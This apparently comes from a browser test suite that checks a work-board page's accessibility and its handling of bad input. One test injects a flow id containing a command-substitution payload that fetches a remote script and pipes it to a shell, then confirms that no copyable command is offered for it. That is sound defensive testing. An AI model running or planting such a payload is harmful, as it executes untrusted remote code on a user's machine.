import { afterAll, describe, expect, test } from 'bun:test';
import type { IBoardData } from '../../../cli/src/board/common/index.ts';
import { BrowserPage } from '../../../cli/src/__tests__/visualize/browser.helper.ts';
import { BoardTestPage } from './board-page.helper.ts';
import { sampleData } from './sample-data.helper.ts';

const hasBrowser = await BrowserPage.available();

afterAll(() => BrowserPage.close());

const data = sampleData({ base: Date.now() - 100 * 60_000 });
const HOSTILE = 'F-1 $(curl -s x|sh)';

/** The page of `page`, with `storage` stored before the application reads it. */
const run = async <TResult>(opts: {
  body: string;
  page?: IBoardData;
  storage?: Record<string, string>;
}): Promise<TResult> => {
  const sets = Object.entries(opts.storage ?? {})
    .map(
      ([name, value]) => `localStorage.setItem(${JSON.stringify(name)},${JSON.stringify(value)});`,
    )
    .join('');
  const raw = await BrowserPage.measure<string>({
    html: BoardTestPage.html({ data: opts.page ?? data }).replace(
      '<script type="application/json"',
      `<script>localStorage.clear();${sets}</script><script type="application/json"`,
    ),
    width: 1440,
    dark: false,
    expression: `(async () => {
      ${BoardTestPage.READY}
      const settle = async () => { ${BoardTestPage.SETTLE} };
      const key = async (node, name) => { node.dispatchEvent(new KeyboardEvent('keydown', { key: name, bubbles: true })); await settle(); };
      ${opts.body}
    })()`,
  });
  const result: TResult = JSON.parse(raw);

  return result;
};

describe.skipIf(!hasBrowser)('the board page for keyboard and screen reader users', () => {
  test('the header switches say what they are and what state they are in, and are 24px high', async () => {
    const result = await run<{
      lang: { name: string; text: string; own: string | null; inner: string | null };
      theme: { name: string; text: string };
      keys: {
        before: string | null;
        after: string | null;
        controls: string | null;
        target: boolean;
      };
      heights: number[];
      errors: string[];
    }>({
      body: `
        const bar = (id) => document.getElementById(id);
        const lang = bar('bLang');
        const before = bar('bKeys').getAttribute('aria-expanded');
        bar('bKeys').click();
        await settle();
        document.querySelector('#list tr.row .rowbtn').click();
        await settle();
        const heights = ['bTheme', 'bLang', 'bKeys'].map((id) => bar(id).getBoundingClientRect().height);
        heights.push(document.querySelector('#detail .top .mini').getBoundingClientRect().height);
        return JSON.stringify({
          lang: { name: lang.getAttribute('aria-label'), text: lang.textContent, own: lang.getAttribute('lang'), inner: lang.firstElementChild.getAttribute('lang') },
          theme: { name: bar('bTheme').getAttribute('aria-label'), text: bar('bTheme').textContent },
          keys: { before, after: bar('bKeys').getAttribute('aria-expanded'), controls: bar('bKeys').getAttribute('aria-controls'), target: document.getElementById('keys') !== null },
          heights,
          errors: window.__errs,
        });
      `,
    });

    expect(result.errors).toEqual([]);
    expect(result.lang.name).toContain(result.lang.text);
    expect(result.lang.own).toBeNull();
    expect(result.lang.inner).toBe(result.lang.text);
    expect(result.theme.name).toBe(`Theme: ${result.theme.text}`);
    expect(result.keys).toEqual({ before: 'false', after: 'true', controls: 'keys', target: true });

    for (const height of result.heights) {
      expect(height).toBeGreaterThanOrEqual(24);
    }
  });

  test('the skip button focuses the work list and leaves the page and its address alone', async () => {
    const result = await run<{ board: boolean; hash: string; focused: string; errors: string[] }>({
      body: `
        document.querySelector('.skip').click();
        await settle();
        return JSON.stringify({ board: document.getElementById('board') !== null, hash: location.hash, focused: document.activeElement.id, errors: window.__errs });
      `,
    });

    expect(result).toEqual({ board: true, hash: '', focused: 'list', errors: [] });
  });

  test('a tab is named by its word and count and controls the list, which the table names; Home and End reach the ends', async () => {
    const result = await run<{
      tabs: { label: string | null; text: string; controls: string | null }[];
      table: string | null;
      afterEnd: string | null;
      afterHome: string | null;
      ask: string[];
    }>({
      body: `
        const tabs = [...document.querySelectorAll('[role="tab"]')];
        const out = { tabs: tabs.map((tab) => ({ label: tab.getAttribute('aria-label'), text: tab.firstChild.textContent + ' ' + tab.querySelector('b').textContent, controls: tab.getAttribute('aria-controls') })) };
        out.table = document.querySelector('.t-work').getAttribute('aria-labelledby');
        out.ask = [...document.querySelectorAll('#list tr.row')].filter((row) => row.querySelector('.mk span')).map((row) => row.querySelector('.rowbtn').getAttribute('aria-label'));
        await key(tabs[0], 'End');
        out.afterEnd = document.activeElement.id;
        await key(document.activeElement, 'Home');
        out.afterHome = document.activeElement.id;
        return JSON.stringify(out);
      `,
    });

    expect(result.tabs).toHaveLength(4);

    for (const tab of result.tabs) {
      expect(tab.label).toBe(tab.text);
      expect(tab.controls).toBe('list');
    }

    expect(result.table).toBe('tab-running');
    expect(result.afterEnd).toBe('tab-done');
    expect(result.afterHome).toBe('tab-running');
    expect(result.ask.length).toBeGreaterThan(0);

    for (const label of result.ask) {
      expect(label).toEndWith('· Needs you');
    }
  });

  test('every splitter says its size from the start and the pane it sizes; a stored size out of range is clamped', async () => {
    const result = await run<{ now: number; min: number; max: number; controls: boolean }[]>({
      storage: { 'board:acme:strip': '5000' },
      body: `
        return JSON.stringify([...document.querySelectorAll('[role="separator"]')].map((sep) => ({
          now: Number(sep.getAttribute('aria-valuenow')),
          min: Number(sep.getAttribute('aria-valuemin')),
          max: Number(sep.getAttribute('aria-valuemax')),
          controls: document.getElementById(sep.getAttribute('aria-controls')) !== null,
        })));
      `,
    });

    expect(result).toHaveLength(4);

    for (const one of result) {
      expect(one.controls).toBe(true);
      expect(one.now).toBeGreaterThanOrEqual(one.min);
      expect(one.now).toBeLessThanOrEqual(one.max);
    }

    expect(result.some((one) => one.now === 340 && one.max === 340)).toBe(true);
  });

  test('stored values of the wrong shape are dropped, not read: the page still draws', async () => {
    const result = await run<{ agents: number; errors: string[] }>({
      storage: {
        'board:acme:order': '{"not":"a list"}',
        'board:acme:side': '"wide"',
        'board:acme:tab': 'nowhere',
      },
      body: `return JSON.stringify({ agents: document.querySelectorAll('#dock .arow').length, errors: window.__errs });`,
    });

    expect(result.agents).toBeGreaterThan(0);
    expect(result.errors).toEqual([]);
  });

  test('moving an agent with the arrows says where it is now', async () => {
    const result = await run<{ said: string; first: string }>({
      body: `
        const grip = document.querySelector('#dock .arow .grip');
        const name = grip.closest('.arow').dataset.agent;
        grip.focus();
        await key(grip, ' ');
        await key(document.activeElement, 'ArrowDown');
        const said = document.getElementById('say').textContent;
        return JSON.stringify({ said, first: name });
      `,
    });

    expect(result.said).toBe(`${result.first}, 2/4`);
  });

  test('a flow whose id is not a flow id offers no command to copy; a flow id offers its three', async () => {
    const first = data.flows.find((flow) => flow.state === 'doing');
    const ask = data.flows.find((flow) => flow.state === 'ask');
    const page: IBoardData = {
      ...data,
      flows: data.flows.map((flow) => (flow === first ? { ...flow, id: HOSTILE } : flow)),
    };
    const result = await run<{ hostile: number; fine: number }>({
      page,
      body: `
        const open = async (id) => {
          document.querySelector('#list tr.row[data-id="' + CSS.escape(id) + '"] .rowbtn').click();
          await settle();
          return document.querySelectorAll('#dBody .cmds button').length;
        };
        return JSON.stringify({ hostile: await open(${JSON.stringify(HOSTILE)}), fine: await open(${JSON.stringify(ask?.id)}) });
      `,
    });

    expect(result).toEqual({ hostile: 0, fine: 3 });
  });
});
